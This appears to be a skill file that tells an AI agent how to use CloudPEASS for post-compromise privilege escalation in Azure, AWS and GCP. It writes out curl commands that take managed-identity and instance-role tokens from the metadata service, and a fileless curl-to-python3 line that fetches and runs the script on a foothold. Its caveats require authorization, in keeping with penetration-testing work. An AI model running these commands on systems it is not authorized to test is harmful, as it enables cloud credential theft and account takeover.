---
name: cloudpeas
description: Use this skill whenever a task involves post-compromise cloud privilege escalation, enumerating permissions and credentials from inside a breached cloud instance, abusing managed identities / instance metadata (IMDS), finding tokens/keys/role bindings reachable from a compromised VM, App Service, Function, Lambda, or container, mapping cloud privesc paths, or any use of CloudPEASS / cloudpeas. Trigger on phrases like "I have a shell on a cloud VM, what can I reach", "enumerate cloud permissions from this host", "abuse the managed identity", "grab the IMDS token", "find privesc paths in this Azure/AWS/GCP account", "post-exploitation cloud enum", "PEASS for cloud", or any mention of cloudpeas / CloudPEASS directly — even if the user doesn't name it explicitly but the task is post-compromise cloud enumeration and privilege escalation from a foothold.
---

# CloudPEASS (cloudpeas)

## What It Is

CloudPEASS (part of Carlos Polop's PEASS-ng suite) is a post-compromise cloud enumeration and privilege-escalation discovery script. Run from a foothold inside a cloud workload, it harvests reachable credentials, managed-identity/instance-metadata (IMDS) tokens, environment-variable secrets, and local cloud config, then evaluates the identity's effective permissions to surface privilege-escalation and lateral-movement paths across Azure, AWS, and GCP.

**Check installed:** `python3 cloudpeas.py --help` (cloned from the PEASS-ng/CloudPEASS repo — not a packaged binary)
**No root strictly required**, but more privileges/local access yields more findings (reading other users' config, env of other processes, etc.). It is a **cross-platform Python 3 tool** and is **ACTIVE post-exploitation**: it queries the cloud metadata endpoint (`169.254.169.254`) and may use discovered tokens to call cloud control-plane APIs to test permissions — those calls are attributable and may be logged.

---

## How It Works

1. **Provider detection** — fingerprints the environment (Azure / AWS / GCP) from metadata reachability and local artifacts unless `--provider` forces one.
2. **IMDS harvesting** — queries the instance metadata service (`http://169.254.169.254/...`) for managed-identity / instance-role tokens (e.g. Azure `metadata/identity/oauth2/token`, AWS instance profile creds, GCP service-account token).
3. **Local credential discovery** — scans environment variables, `~/.aws/`, `~/.azure/`, GCP application-default-credentials, app settings, and config files for keys/secrets.
4. **Permission enumeration** — uses recovered tokens/creds to enumerate the identity's roles/permissions against the cloud API.
5. **Privesc analysis** — flags dangerous permissions and known escalation primitives (token-grantable resources, role assignments, secret access) the identity can abuse.
6. **Severity output** — findings are colour-coded (RED critical / YELLOW interesting / GREEN info) to triage next-hop credentials fast.

**Default behavior** (`python3 cloudpeas.py`): auto-detects the provider and runs the full enumeration (IMDS + local creds + permission checks), printing colour-coded findings to stdout.

---

## Agent Integration — Hannibal

- **Invoke:** subprocess shell **on the compromised host** — `python3 cloudpeas.py [--provider azure|aws|gcp]`. There is no global binary; run the cloned script. For a memory-only foothold you can pipe it in (see Common Commands). Note: upstream CloudPEASS ships provider-specific entrypoints (e.g. `AzurePEASS.py`, `AWSPEASS.py`, `GCPPEASS.py`); confirm the exact script name/flags with `--help`.
- **Privileges:** runs as the current user; root/local-admin broadens what config/secrets it can read but is not mandatory for IMDS-based findings.
- **Timeouts:** typically ~30s–3 min — bounded by how many cloud API permission checks it runs. Slow or rate-limited control-plane APIs can extend it; bound with an external timeout if needed.
- **Exit codes:** `0` on normal completion; non-zero on a hard error (no network to IMDS, missing Python deps). Findings live in stdout, not the exit code — parse for the RED/critical lines.
- **Nothing-found vs failure:** no IMDS token + no local creds with a clean exit can mean the workload genuinely has no attached identity/secrets (a real result), or that egress to the metadata IP is blocked (IMDS hardening). Check whether `169.254.169.254` is reachable to tell them apart — unreachable metadata is an environment condition, not a tool crash.
- **Output:** colour-coded text; capture with `| tee cloudpeas_output.txt`. RED = tokens/creds found (immediate privesc), YELLOW = accessible metadata/env config, GREEN = informational.
- **Cleanup:** the script writes nothing target-side by default beyond any output file you redirect; however, the **API calls it makes are logged** in the cloud account (CloudTrail / Azure Activity / GCP Audit Logs) — there is no way to "clean" those. Remove any output file you saved on the host.
- **Chain output to:** recovered tokens/keys feed `az` / `aws` / `gcloud` CLIs and **ScoutSuite / cloudsploit / Prowler** (now-authenticated full account audit), `pacu` (AWS exploitation), and lateral movement to other resources the identity can reach. Pair with **cloud-enum** (which finds external assets unauthenticated) — CloudPEASS is the *inside-the-account* counterpart.

---

## Decision Tree — Pick Your Command

| Goal | Command |
|------|---------|
| Full auto post-compromise enum | `python3 cloudpeas.py` |
| Force Azure checks | `python3 cloudpeas.py --provider azure` |
| Force AWS checks | `python3 cloudpeas.py --provider aws` |
| Force GCP checks | `python3 cloudpeas.py --provider gcp` |
| Save output for the report | `python3 cloudpeas.py | tee cloudpeas_output.txt` |
| Run on a host with no Python file written to disk | `curl -L <release-url>/cloudpeas.py | python3` |
| Just grab the Azure IMDS token manually | see IMDS curl in Common Commands |

---

## IMDS / Metadata Endpoints (manual fallback)

If the script is unavailable, these are the metadata endpoints CloudPEASS leans on. All are reached from inside the workload at `169.254.169.254`.

| Cloud | Token / creds endpoint | Header / note |
|-------|------------------------|---------------|
| Azure | `http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/` | header `Metadata: true` |
| AWS (IMDSv1) | `http://169.254.169.254/latest/meta-data/iam/security-credentials/<role>` | no header; IMDSv2 needs a token first |
| AWS (IMDSv2) | `PUT http://169.254.169.254/latest/api/token` then `GET .../iam/security-credentials/<role>` | header `X-aws-ec2-metadata-token` |
| GCP | `http://169.254.169.254/computeMetadata/v1/instance/service-accounts/default/token` | header `Metadata-Flavor: Google` |

---

## Findings Severity Guide

| Colour | Meaning | Examples |
|--------|---------|----------|
| **RED** | Critical — immediate privesc/credential | IMDS managed-identity token, instance-profile creds, secret in env/config, role with dangerous permissions |
| **YELLOW** | Interesting | Reachable metadata, env vars with cloud config, app-settings, accessible config files |
| **GREEN** | Informational | Provider detected, IMDS reachable, identity present |

---

## Common Commands

```bash
# Full automatic post-compromise enumeration (run ON the compromised host)
python3 cloudpeas.py

# Azure-specific run, saved for the report
python3 cloudpeas.py --provider azure | tee cloudpeas_azure.txt

# AWS / GCP focus
python3 cloudpeas.py --provider aws  | tee cloudpeas_aws.txt
python3 cloudpeas.py --provider gcp  | tee cloudpeas_gcp.txt

# Fileless: stream the script straight into python on the foothold
curl -L https://github.com/carlospolop/CloudPEASS/releases/latest/download/cloudpeas.py | python3

# Manual fallback — grab the Azure managed-identity token directly
curl -s -H "Metadata: true" \
  "http://169.254.169.254/metadata/identity/oauth2/token?api-version=2018-02-01&resource=https://management.azure.com/"

# Manual fallback — AWS IMDSv2 instance role creds
TOKEN=$(curl -s -X PUT "http://169.254.169.254/latest/api/token" \
  -H "X-aws-ec2-metadata-token-ttl-seconds: 60")
ROLE=$(curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/)
curl -s -H "X-aws-ec2-metadata-token: $TOKEN" \
  http://169.254.169.254/latest/meta-data/iam/security-credentials/$ROLE

# Chain: use a recovered Azure token to enumerate the account, then full audit
az login --identity                 # if the managed identity is usable
scout azure --cli                   # ScoutSuite full audit once authenticated
```

---

## Caveats

- **Authorization required.** This is active post-exploitation. Only run it on hosts you have explicit authorization to compromise and enumerate. Using recovered tokens to call cloud APIs is real access to the client's account.
- **It is logged.** Control-plane API calls (CloudTrail / Azure Activity Log / GCP Audit Logs) and IMDS access patterns can be recorded — there is no stealth guarantee and no way to erase those provider-side logs.
- **IMDS hardening blocks it.** IMDSv2-only (AWS), metadata firewalling, or no attached identity means fewer/no token findings — that is an environment condition, not a tool failure.
- **Not a packaged binary.** Clone from `github.com/carlospolop/CloudPEASS`; the upstream layout uses provider-specific scripts and flags — confirm the exact invocation with `--help`.
- **Tokens are short-lived.** IMDS-issued tokens expire (minutes to ~1 hour); use them promptly and re-fetch as needed.
- **Handle loot carefully.** Recovered credentials/secrets are highly sensitive client material — store and transmit them according to engagement rules; do not exfiltrate beyond scope.
- **Distinct from cloud-enum.** cloud-enum finds *external/public* assets unauthenticated; CloudPEASS runs *inside* a compromised workload to escalate — don't confuse the two.
